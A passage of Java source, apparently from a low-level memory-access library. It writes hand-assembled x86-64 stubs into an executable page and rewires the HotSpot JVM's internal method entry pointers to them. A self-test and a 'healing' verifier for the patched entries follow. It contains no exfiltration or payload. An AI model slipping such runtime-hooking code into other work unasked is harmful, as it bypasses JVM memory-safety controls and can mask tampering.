            putStub(s, page + 0x340L, new byte[]{ 0x4E, (byte) 0x89, 0x0C, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x360L, new byte[]{ 0x48, (byte) 0x8B, 0x54, 0x24, 0x28, 0x48, (byte) 0x8B, 0x44, 0x24, 0x18, 0x48, (byte) 0x8B, 0x4C, 0x24, 0x08, 0x48, (byte) 0x89, 0x0C, 0x02, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x380L, new byte[]{ 0x42, 0x0F, (byte) 0xBE, 0x04, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x3A0L, new byte[]{ 0x48, (byte) 0x8B, 0x54, 0x24, 0x18, 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, 0x0F, (byte) 0xBE, 0x04, 0x02, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x3C0L, new byte[]{ 0x46, (byte) 0x88, 0x0C, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x3E0L, new byte[]{ 0x48, (byte) 0x8B, 0x54, 0x24, 0x20, 0x48, (byte) 0x8B, 0x44, 0x24, 0x10, (byte) 0x8B, 0x4C, 0x24, 0x08, (byte) 0x88, 0x0C, 0x02, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });



            putStub(s, page + 0x400L, new byte[]{
                0x4C, (byte) 0x89, (byte) 0xC8,
                (byte) 0xF0, 0x4A, 0x0F, (byte) 0xB1, 0x3C, 0x02,
                0x0F, (byte) 0x94, (byte) 0xC0,
                0x0F, (byte) 0xB6, (byte) 0xC0,
                (byte) 0xC3
            });
            putStub(s, page + 0x420L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x38,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x28,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x18,
                0x4C, (byte) 0x8B, 0x4C, 0x24, 0x08,
                (byte) 0xF0, 0x4E, 0x0F, (byte) 0xB1, 0x0C, 0x02,
                0x0F, (byte) 0x94, (byte) 0xC0,
                0x0F, (byte) 0xB6, (byte) 0xC0,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x480L, new byte[]{
                0x44, (byte) 0x89, (byte) 0xC8,
                (byte) 0xF0, 0x42, 0x0F, (byte) 0xC1, 0x04, 0x02,
                (byte) 0xC3
            });
            putStub(s, page + 0x4A0L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x20,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x10,
                (byte) 0x8B, 0x44, 0x24, 0x08,
                (byte) 0xF0, 0x42, 0x0F, (byte) 0xC1, 0x04, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x4C0L, new byte[]{ 0x42, (byte) 0x8B, 0x04, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x4E0L, new byte[]{ 0x48, (byte) 0x8B, 0x54, 0x24, 0x18, 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, (byte) 0x8B, 0x04, 0x02, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x500L, new byte[]{ 0x4A, (byte) 0x8B, 0x04, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x520L, new byte[]{ 0x48, (byte) 0x8B, 0x54, 0x24, 0x18, 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, 0x48, (byte) 0x8B, 0x04, 0x02, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });



            putStub(s, page + 0x540L, new byte[]{ 0x48, (byte) 0x8B, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x560L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, 0x48, (byte) 0x8B, 0x00, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x580L, new byte[]{
                0x4C, (byte) 0x89, (byte) 0xC0,
                (byte) 0xF0, 0x4C, 0x0F, (byte) 0xB1, 0x0A,
                0x0F, (byte) 0x94, (byte) 0xC0,
                0x0F, (byte) 0xB6, (byte) 0xC0,
                (byte) 0xC3
            });
            putStub(s, page + 0x5A0L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x28,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x18,
                0x4C, (byte) 0x8B, 0x4C, 0x24, 0x08,
                (byte) 0xF0, 0x4C, 0x0F, (byte) 0xB1, 0x0A,
                0x0F, (byte) 0x94, (byte) 0xC0,
                0x0F, (byte) 0xB6, (byte) 0xC0,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x5E0L, new byte[]{
                0x4C, (byte) 0x89, (byte) 0xC0,
                0x48, (byte) 0x87, 0x02,
                (byte) 0xC3
            });
            putStub(s, page + 0x600L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x18,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x08,
                0x48, (byte) 0x87, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x620L, new byte[]{
                0x44, (byte) 0x89, (byte) 0xC8,
                (byte) 0xF0, 0x42, 0x0F, (byte) 0xB1, 0x3C, 0x02,
                0x0F, (byte) 0x94, (byte) 0xC0,
                0x0F, (byte) 0xB6, (byte) 0xC0,
                (byte) 0xC3
            });
            putStub(s, page + 0x640L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x28,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x18,
                (byte) 0x8B, 0x44, 0x24, 0x10,
                (byte) 0x8B, 0x4C, 0x24, 0x08,
                (byte) 0xF0, 0x42, 0x0F, (byte) 0xB1, 0x0C, 0x02,
                0x0F, (byte) 0x94, (byte) 0xC0,
                0x0F, (byte) 0xB6, (byte) 0xC0,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x680L, new byte[]{
                0x42, (byte) 0x8B, 0x04, 0x02,
                (byte) 0x85, (byte) 0xC0,
                0x74, 0x08,
                (byte) 0x89, (byte) 0xF9,
                0x48, (byte) 0xD3, (byte) 0xE0,
                0x4C, 0x01, (byte) 0xC8,
                (byte) 0xC3
            });
            putStub(s, page + 0x6A0L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x30,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x20,
                0x4C, (byte) 0x8B, 0x4C, 0x24, 0x10,
                (byte) 0x8B, 0x4C, 0x24, 0x08,
                0x42, (byte) 0x8B, 0x04, 0x02,
                (byte) 0x85, (byte) 0xC0,
                0x74, 0x06,
                0x48, (byte) 0xD3, (byte) 0xE0,
                0x4C, 0x01, (byte) 0xC8,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x6E0L, new byte[]{ 0x4A, (byte) 0x8B, 0x04, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x700L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x18,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x08,
                0x48, (byte) 0x8B, 0x04, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x740L, new byte[]{ 0x42, 0x0F, (byte) 0xBF, 0x04, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x760L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x18,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x08,
                0x0F, (byte) 0xBF, 0x04, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x780L, new byte[]{ 0x66, 0x46, (byte) 0x89, 0x0C, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x7A0L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x20,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x10,
                (byte) 0x8B, 0x4C, 0x24, 0x08,
                0x66, (byte) 0x89, 0x0C, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x7C0L, new byte[]{ 0x0F, (byte) 0xAE, (byte) 0xE8, (byte) 0xC3 });
            putStub(s, page + 0x7E0L, new byte[]{ 0x0F, (byte) 0xAE, (byte) 0xE8, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x800L, new byte[]{
                0x44, (byte) 0x89, (byte) 0xC0,
                (byte) 0xF0, 0x44, 0x0F, (byte) 0xB1, 0x0A,
                0x0F, (byte) 0x94, (byte) 0xC0,
                0x0F, (byte) 0xB6, (byte) 0xC0,
                (byte) 0xC3
            });
            putStub(s, page + 0x820L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x18,
                (byte) 0x8B, 0x44, 0x24, 0x10,
                (byte) 0x8B, 0x4C, 0x24, 0x08,
                (byte) 0xF0, 0x0F, (byte) 0xB1, 0x0A,
                0x0F, (byte) 0x94, (byte) 0xC0,
                0x0F, (byte) 0xB6, (byte) 0xC0,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x860L, new byte[]{
                0x4C, (byte) 0x89, (byte) 0xC8,
                (byte) 0xF0, 0x4A, 0x0F, (byte) 0xC1, 0x04, 0x02,
                (byte) 0xC3
            });
            putStub(s, page + 0x880L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x28,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x18,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x08,
                (byte) 0xF0, 0x4A, 0x0F, (byte) 0xC1, 0x04, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x8C0L, new byte[]{
                0x4C, (byte) 0x89, (byte) 0xC8,
                (byte) 0xF0, 0x4A, 0x0F, (byte) 0xB1, 0x3C, 0x02,
                (byte) 0xC3
            });
            putStub(s, page + 0x8E0L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x38,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x28,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x18,
                0x4C, (byte) 0x8B, 0x4C, 0x24, 0x08,
                (byte) 0xF0, 0x4E, 0x0F, (byte) 0xB1, 0x0C, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x920L, new byte[]{
                0x44, (byte) 0x89, (byte) 0xC8,
                (byte) 0xF0, 0x42, 0x0F, (byte) 0xB1, 0x3C, 0x02,
                (byte) 0xC3
            });
            putStub(s, page + 0x940L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x28,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x18,
                (byte) 0x8B, 0x44, 0x24, 0x10,
                (byte) 0x8B, 0x4C, 0x24, 0x08,
                (byte) 0xF0, 0x42, 0x0F, (byte) 0xB1, 0x0C, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x980L, new byte[]{
                0x44, (byte) 0x89, (byte) 0xC8,
                0x42, (byte) 0x87, 0x04, 0x02,
                (byte) 0xC3
            });
            putStub(s, page + 0x9A0L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x20,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x10,
                (byte) 0x8B, 0x44, 0x24, 0x08,
                0x42, (byte) 0x87, 0x04, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });


            putStub(s, page + 0x9C0L, new byte[]{
                0x4C, (byte) 0x89, (byte) 0xC8,
                0x4A, (byte) 0x87, 0x04, 0x02,
                (byte) 0xC3
            });
            putStub(s, page + 0x9E0L, new byte[]{
                0x48, (byte) 0x8B, 0x54, 0x24, 0x28,
                0x4C, (byte) 0x8B, 0x44, 0x24, 0x18,
                0x48, (byte) 0x8B, 0x44, 0x24, 0x08,
                0x4A, (byte) 0x87, 0x04, 0x02,
                0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1
            });

            s.fullFence();

            byte[] snap = new byte[0xA20];
            int stubAb = HookArmor.resolveArrayBase(s, false);
            boolean stubFast = HookArmor.canFastChunk(s, false, stubAb, page);
            if (!stubFast || !HookArmor.copyChunk(s, false, stubAb, page, snap, snap.length))
            {
                for (int i = 0; i < snap.length; i++) snap[i] = s.getByte(page + i);
            }
            STUB_PAGE = page;
            STUB_SNAPSHOT = snap;
            sys.protectInit(s, page, 4096L, PAGE_EXECUTE_READ);
            s.fullFence();

            java.util.HashMap<String, Long> methodMap = null;
            if (isPlausiblePtr(vm.selfKlass))
            {
                long mArr = s.getLong(vm.selfKlass + vm.ikMethodsOffset);
                if (isPlausiblePtr(mArr))
                {
                    int mCnt = s.getInt(mArr);
                    if (mCnt > 0 && mCnt <= 4096)
                    {
                        long[] mPtrs = loadMethodPtrs(s, stubAb, stubFast, mArr, mCnt);
                        methodMap = buildMethodMap(s, vm, stubAb, stubFast, mPtrs);
                    }
                }
            }
            if (methodMap == null) methodMap = new java.util.HashMap<>(4);

            List<StubLock> locks = new ArrayList<>(35);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetByte", "(J)B", page + 0x020L, page + 0x000L);
            lock3EntriesMap(s, vm, methodMap, locks, "directPutByte", "(JB)V", page + 0x060L, page + 0x040L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetShort", "(J)S", page + 0x0A0L, page + 0x080L);
            lock3EntriesMap(s, vm, methodMap, locks, "directPutShort", "(JS)V", page + 0x0E0L, page + 0x0C0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetInt", "(J)I", page + 0x120L, page + 0x100L);
            lock3EntriesMap(s, vm, methodMap, locks, "directPutInt", "(JI)V", page + 0x160L, page + 0x140L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetLong", "(J)J", page + 0x1A0L, page + 0x180L);
            lock3EntriesMap(s, vm, methodMap, locks, "directPutLong", "(JJ)V", page + 0x1E0L, page + 0x1C0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directFullFence", "()V", page + 0x220L, page + 0x200L);
            lock3EntriesMap(s, vm, methodMap, locks, "directStoreFence", "()V", page + 0x260L, page + 0x240L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetObjInt", "(Ljava/lang/Object;J)I", page + 0x2A0L, page + 0x280L);
            lock3EntriesMap(s, vm, methodMap, locks, "directPutObjInt", "(Ljava/lang/Object;JI)V", page + 0x2E0L, page + 0x2C0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetObjLong", "(Ljava/lang/Object;J)J", page + 0x320L, page + 0x300L);
            lock3EntriesMap(s, vm, methodMap, locks, "directPutObjLong", "(Ljava/lang/Object;JJ)V", page + 0x360L, page + 0x340L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetObjByte", "(Ljava/lang/Object;J)B", page + 0x3A0L, page + 0x380L);
            lock3EntriesMap(s, vm, methodMap, locks, "directPutObjByte", "(Ljava/lang/Object;JB)V", page + 0x3E0L, page + 0x3C0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directCasObjLong", "(Ljava/lang/Object;JJJ)Z", page + 0x420L, page + 0x400L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetAndAddObjInt", "(Ljava/lang/Object;JI)I", page + 0x4A0L, page + 0x480L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetObjIntVolatile", "(Ljava/lang/Object;J)I", page + 0x4E0L, page + 0x4C0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetObjLongVolatile", "(Ljava/lang/Object;J)J", page + 0x520L, page + 0x500L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetUncompressedObject", "(J)Ljava/lang/Object;", page + 0x560L, page + 0x540L);
            lock3EntriesMap(s, vm, methodMap, locks, "directCasLong", "(JJJ)Z", page + 0x5A0L, page + 0x580L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetAndSetLong", "(JJ)J", page + 0x600L, page + 0x5E0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directCasObjInt", "(Ljava/lang/Object;JII)Z", page + 0x640L, page + 0x620L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetObjRefCompressed", "(Ljava/lang/Object;JJI)Ljava/lang/Object;", page + 0x6A0L, page + 0x680L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetObjRefUncompressed", "(Ljava/lang/Object;J)Ljava/lang/Object;", page + 0x700L, page + 0x6E0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetObjShort", "(Ljava/lang/Object;J)S", page + 0x760L, page + 0x740L);
            lock3EntriesMap(s, vm, methodMap, locks, "directPutObjShort", "(Ljava/lang/Object;JS)V", page + 0x7A0L, page + 0x780L);
            lock3EntriesMap(s, vm, methodMap, locks, "directLoadFence", "()V", page + 0x7E0L, page + 0x7C0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directCasInt", "(JII)Z", page + 0x820L, page + 0x800L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetAndAddObjLong", "(Ljava/lang/Object;JJ)J", page + 0x880L, page + 0x860L);
            lock3EntriesMap(s, vm, methodMap, locks, "directCompareAndExchangeObjLong", "(Ljava/lang/Object;JJJ)J", page + 0x8E0L, page + 0x8C0L);
            lock3EntriesMap(s, vm, methodMap, locks, "directCompareAndExchangeObjInt", "(Ljava/lang/Object;JII)I", page + 0x940L, page + 0x920L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetAndSetObjInt", "(Ljava/lang/Object;JI)I", page + 0x9A0L, page + 0x980L);
            lock3EntriesMap(s, vm, methodMap, locks, "directGetAndSetObjLong", "(Ljava/lang/Object;JJ)J", page + 0x9E0L, page + 0x9C0L);

            SELF_KLASS = vm.selfKlass;
            LOCKED_STUBS = locks.toArray(new StubLock[0]);
            if (locks.size() != 35)
            {
                unbindAllStubLocks(s, vm);
                return false;
            }
            return true;
        } catch (Throwable ignored)
        {
            return false;
        }
    }

    private static final void lock3EntriesMap(
            Scaffold s, VmLayout vm, java.util.HashMap<String, Long> methodMap,
            List<StubLock> out, String name, String desc, long interpStub, long compStub)
    {
        Long found = methodMap.get(name + desc);
        long m = found != null ? found.longValue() : 0L;
        if (m == 0L) return;
        long origI2i = s.getLong(m + vm.methodI2iEntryOffset);
        long origInterp = s.getLong(m + vm.methodFromInterpretedEntryOffset);
        long origComp = s.getLong(m + vm.methodFromCompiledEntryOffset);
        SyscallEngine.markNoInlineNoJit(s, vm, m);
        if (vm.methodCodeOffset > 0L)
        {
            s.putLong(m + vm.methodCodeOffset, 0L);
        }
        s.putLong(m + vm.methodI2iEntryOffset, interpStub);
        s.putLong(m + vm.methodFromInterpretedEntryOffset, interpStub);
        s.putLong(m + vm.methodFromCompiledEntryOffset, compStub);
        s.fullFence();
        out.add(new StubLock(name, desc, m, interpStub, compStub, origI2i, origInterp, origComp));
    }

    private static final void lock3Entries(
            Scaffold s, VmLayout vm, List<StubLock> out, String name, String desc, long interpStub, long compStub)
    {
        long m = vm.findMethodInSelf(s, name, desc);
        if (m == 0L) return;
        long origI2i = s.getLong(m + vm.methodI2iEntryOffset);
        long origInterp = s.getLong(m + vm.methodFromInterpretedEntryOffset);
        long origComp = s.getLong(m + vm.methodFromCompiledEntryOffset);
        SyscallEngine.markNoInlineNoJit(s, vm, m);
        if (vm.methodCodeOffset > 0L)
        {
            s.putLong(m + vm.methodCodeOffset, 0L);
        }
        s.putLong(m + vm.methodI2iEntryOffset, interpStub);
        s.putLong(m + vm.methodFromInterpretedEntryOffset, interpStub);
        s.putLong(m + vm.methodFromCompiledEntryOffset, compStub);
        s.fullFence();
        out.add(new StubLock(name, desc, m, interpStub, compStub, origI2i, origInterp, origComp));
    }

    private static final void unbindAllStubLocks(Scaffold s, VmLayout vm)
    {
        StubLock[] stubs = LOCKED_STUBS;
        LOCKED_STUBS = new StubLock[0];
        if (s == null || vm == null || stubs.length == 0) return;
        for (StubLock st : stubs)
        {
            long m = st.method;
            if (!isPlausiblePtr(m)) continue;
            s.putLong(m + vm.methodI2iEntryOffset, st.origI2i);
            s.putLong(m + vm.methodFromInterpretedEntryOffset, st.origInterp);
            s.putLong(m + vm.methodFromCompiledEntryOffset, st.origComp);
        }
        s.fullFence();
    }

    private static final boolean selfTestWeldedStubs(VmLayout vm)
    {
        long mem = 0L;
        try
        {
            mem = directAllocateMemory(64L);
            if (mem == 0L) return false;
            directPutLong(mem, 0x51A7C3E9B24D80F1L);
            if (directGetLong(mem) != 0x51A7C3E9B24D80F1L) return false;
            directPutInt(mem + 8L, 0x13579BDF);
            if (directGetInt(mem + 8L) != 0x13579BDF) return false;
            directPutShort(mem + 12L, (short) 0x5A3C);
            if (directGetShort(mem + 12L) != (short) 0x5A3C) return false;
            directPutByte(mem + 14L, (byte) 0xA7);
            if (directGetByte(mem + 14L) != (byte) 0xA7) return false;

            byte[] buf = new byte[16];
            int base = directArrayBaseOffset(byte[].class);
            if (base <= 0) return false;
            directPutObjByte(buf, base + 3L, (byte) 0x7E);
            if (directGetObjByte(buf, base + 3L) != (byte) 0x7E) return false;
            directPutObjLong(buf, base, 0x243F6A8885A308D3L);
            if (directGetObjLong(buf, base) != 0x243F6A8885A308D3L) return false;

            SelfTestCell cell = directAllocateInstance(SelfTestCell.class);
            long slotOff = resolveFieldOffsetMeta(SelfTestCell.class, "slot", false);
            long cntOff = resolveFieldOffsetMeta(SelfTestCell.class, "count", false);
            if (slotOff <= 0L || cntOff <= 0L) return false;
            if (directGetObjLongVolatile(cell, slotOff) != 0L) return false;
            directPutObjLong(cell, slotOff, 0x243F6A8885A308D3L);
            if (directCasObjLong(cell, slotOff, 0x1111L, 0x2222L)) return false;
            if (!directCasObjLong(cell, slotOff, 0x243F6A8885A308D3L, 0xA4093822299F31D0L)) return false;
            if (directGetObjLongVolatile(cell, slotOff) != 0xA4093822299F31D0L) return false;
            directPutObjInt(cell, cntOff, 0x13198A2E);
            if (directGetAndAddObjInt(cell, cntOff, 0x03707344) != 0x13198A2E) return false;
            if (directGetObjIntVolatile(cell, cntOff) != (0x13198A2E + 0x03707344)) return false;

            directSetMemory(mem + 16L, 24L, (byte) 0x5A);
            if (directGetLong(mem + 16L) != 0x5A5A5A5A5A5A5A5AL) return false;
            directPutLong(mem, 0x0123456789ABCDEFL);
            directPutLong(mem + 8L, 0xFEDCBA9876543210L);
            directCopyMemory(null, mem, buf, base, 16L);
            if (directGetObjLong(buf, base) != 0x0123456789ABCDEFL
                    || directGetObjLong(buf, base + 8L) != 0xFEDCBA9876543210L) return false;
            directCopyMemory(buf, base, null, mem + 32L, 16L);
            if (directGetLong(mem + 32L) != 0x0123456789ABCDEFL
                    || directGetLong(mem + 40L) != 0xFEDCBA9876543210L) return false;
            directCopyMemory(null, mem + 32L, null, mem + 36L, 12L);
            if (directGetInt(mem + 36L) != 0x89ABCDEF || directGetInt(mem + 40L) != 0x01234567) return false;

            long mirrorHandle = directGetLong(vm.selfKlass + vm.klassJavaMirrorOffset);
            if (mirrorHandle != 0L && directGetLong(mirrorHandle) != 0L)
            {
                if (directGetUncompressedObject(mirrorHandle) != boot_DirectMemory$$Lambda$0.class) return false;
            }
            if (!directCasLong(mem, 0x0123456789ABCDEFL, 0x5555666677778888L)) return false;
            if (directCasLong(mem, 0x0123456789ABCDEFL, 0x9999L)) return false;
            if (directGetAndSetLong(mem, 0x1111222233334444L) != 0x5555666677778888L) return false;
            if (directGetLong(mem) != 0x1111222233334444L) return false;
            if (!directCasObjInt(cell, cntOff, 0x13198A2E + 0x03707344, 0x2468ACE1)) return false;
            if (directGetObjInt(cell, cntOff) != 0x2468ACE1) return false;
            long refOff = resolveFieldOffsetMeta(SelfTestCell.class, "refSlot", false);
            long nullOff = resolveFieldOffsetMeta(SelfTestCell.class, "nullSlot", false);
            if (refOff <= 0L || nullOff <= 0L) return false;
            cell.refSlot = boot_DirectMemory$$Lambda$0.class;
            cell.nullSlot = null;
            if (directGetObjRefStub(vm, cell, nullOff) != null) return false;
            if (directGetObjRefStub(vm, cell, refOff) != boot_DirectMemory$$Lambda$0.class) return false;


            long sOff = resolveFieldOffsetMeta(SelfTestCell.class, "sSlot", false);
            long bOff = resolveFieldOffsetMeta(SelfTestCell.class, "bSlot", false);
            if (sOff <= 0L || bOff <= 0L) return false;
            directPutObjShort(cell, sOff, (short) 0x6B4D);
            if (directGetObjShort(cell, sOff) != (short) 0x6B4D) return false;
            if (!directCasObjShort(cell, sOff, (short) 0x6B4D, (short) 0x2E71)) return false;
            if (directGetObjShort(cell, sOff) != (short) 0x2E71) return false;
            directPutObjByte(cell, bOff, (byte) 0x35);
            if (directCompareAndExchangeObjByte(cell, bOff, (byte) 0x35, (byte) 0x69) != (byte) 0x35) return false;
            if (directGetObjByte(cell, bOff) != (byte) 0x69) return false;
            if (directGetAndBitwiseOrObjByte(cell, bOff, (byte) 0x10) != (byte) 0x69) return false;
            if (directGetObjByte(cell, bOff) != (byte) 0x79) return false;
            directPutInt(mem + 8L, 0x10203040);
            if (!directCasInt(mem + 8L, 0x10203040, 0x50607080)) return false;
            if (directCasInt(mem + 8L, 0x10203040, 0x11111111)) return false;
            if (directGetInt(mem + 8L) != 0x50607080) return false;
            directPutObjLong(cell, slotOff, 100L);
            if (directGetAndAddObjLong(cell, slotOff, 45L) != 100L) return false;
            if (directGetObjLong(cell, slotOff) != 145L) return false;
            if (directCompareAndExchangeObjLong(cell, slotOff, 999L, 1L) != 145L) return false;
            if (directCompareAndExchangeObjLong(cell, slotOff, 145L, 777L) != 145L) return false;
            if (directGetAndSetObjLong(cell, slotOff, 888L) != 777L) return false;
            if (directGetObjLong(cell, slotOff) != 888L) return false;
            directPutObjInt(cell, cntOff, 42);
            if (directCompareAndExchangeObjInt(cell, cntOff, 7, 9) != 42) return false;
            if (directCompareAndExchangeObjInt(cell, cntOff, 42, 99) != 42) return false;
            if (directGetAndSetObjInt(cell, cntOff, 123) != 99) return false;
            if (directGetObjInt(cell, cntOff) != 123) return false;
            if (directGetAndBitwiseXorObjInt(cell, cntOff, 0xFF) != 123) return false;
            if (directGetObjInt(cell, cntOff) != (123 ^ 0xFF)) return false;

            directPutInt(mem + 16L, 0x11223344);
            directCopySwapMemory(null, mem + 16L, null, mem + 20L, 4L, 4L);
            if (directGetInt(mem + 20L) != 0x44332211) return false;
            directPutLongUnaligned(buf, base + 1L, 0x0102030405060708L, true);
            if (directGetLongUnaligned(buf, base + 1L, true) != 0x0102030405060708L) return false;
            long resized = directReallocateMemory(mem, 128L);
            if (resized == 0L) return false;
            mem = resized;
            if (directGetInt(mem + 20L) != 0x44332211) return false;
            directLoadFence();
            directStoreFence();
            directFullFence();
            return true;
        } catch (Throwable ignored)
        {
            return false;
        } finally
        {
            if (mem != 0L) directFreeMemory(mem);
        }
    }

    private static final boolean containsMethodPtr(Scaffold sc, long methodsArr, int len, long targetMethod)
    {
        for (int j = 0; j < len; j++)
        {
            long addr = methodsArr + 8L + (long) j * 8L;
            long cur = sc != null ? sc.getLong(addr) : directGetLong(addr);
            if (cur == targetMethod)
            {
                return true;
            }
        }
        return false;
    }

    static final int verifyStubLocks()
    {
        if (Boolean.TRUE.equals(IN_VERIFY_STUBS.get())) return 0;
        VmLayout vm = VM;
        if (vm == null) return 0;
        StubLock[] stubs = LOCKED_STUBS;
        SyscallEngine sys = SYSCALL;
        if (stubs.length == 0 && sys == null) return 0;
        Scaffold sc = SCAFFOLD;

        IN_VERIFY_STUBS.set(Boolean.TRUE);
        try
        {
            int healed = 0;
            int ab = HookArmor.resolveArrayBase(sc, sc == null);
            boolean fast = false;



            long ik = SELF_KLASS;
            if (!isPlausiblePtr(ik) && vm.klassOffset > 0)
            {
                ik = (sc != null && sc.hasObjRw())
                        ? sc.getObjLong(boot_DirectMemory$$Lambda$0.class, (long) vm.klassOffset)
                        : directGetObjLong(boot_DirectMemory$$Lambda$0.class, (long) vm.klassOffset);
                SELF_KLASS = ik;
            }
            if (isPlausiblePtr(ik))
            {
                long methodsArr = (sc != null) ? sc.getLong(ik + vm.ikMethodsOffset) : directGetLong(ik + vm.ikMethodsOffset);
                if (isPlausiblePtr(methodsArr))
                {
                    int methodCount = (sc != null) ? sc.getInt(methodsArr) : directGetInt(methodsArr);
                    if (methodCount > 0 && methodCount <= 4096)
                    {
                        fast = HookArmor.canFastChunk(sc, sc == null, ab, methodsArr);
                        long[] methodPtrs = loadMethodPtrs(sc, ab, fast, methodsArr, methodCount);
                        long minOff = Math.min(Math.min(vm.methodI2iEntryOffset, vm.methodFromInterpretedEntryOffset), vm.methodFromCompiledEntryOffset);
                        long maxOff = Math.max(Math.max(vm.methodI2iEntryOffset, vm.methodFromInterpretedEntryOffset), vm.methodFromCompiledEntryOffset);
                        if (vm.methodCodeOffset > 0L)
                        {
